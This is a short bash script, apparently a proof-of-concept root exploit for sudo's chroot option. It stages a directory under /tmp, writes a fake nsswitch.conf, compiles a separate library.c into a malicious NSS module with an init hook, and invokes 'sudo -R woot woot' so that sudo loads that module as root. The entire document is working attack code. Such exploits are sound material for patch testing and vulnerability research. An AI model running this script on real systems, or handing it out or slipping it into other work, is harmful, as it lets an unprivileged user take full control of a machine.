#!/bin/bash
SRC_DIR=$(dirname "$(readlink -f "$0")")
STAGE=$(mktemp -d /tmp/sudowoot.XXXXXX)
cd "$STAGE" || exit 1
mkdir -p woot/etc libnss_
cp /etc/group woot/etc/group
echo "passwd: /woot1337" > woot/etc/nsswitch.conf
gcc -shared -fPIC -Wl,-init,woot -o libnss_/woot1337.so.2 "$SRC_DIR/library.c"
sudo -R woot woot
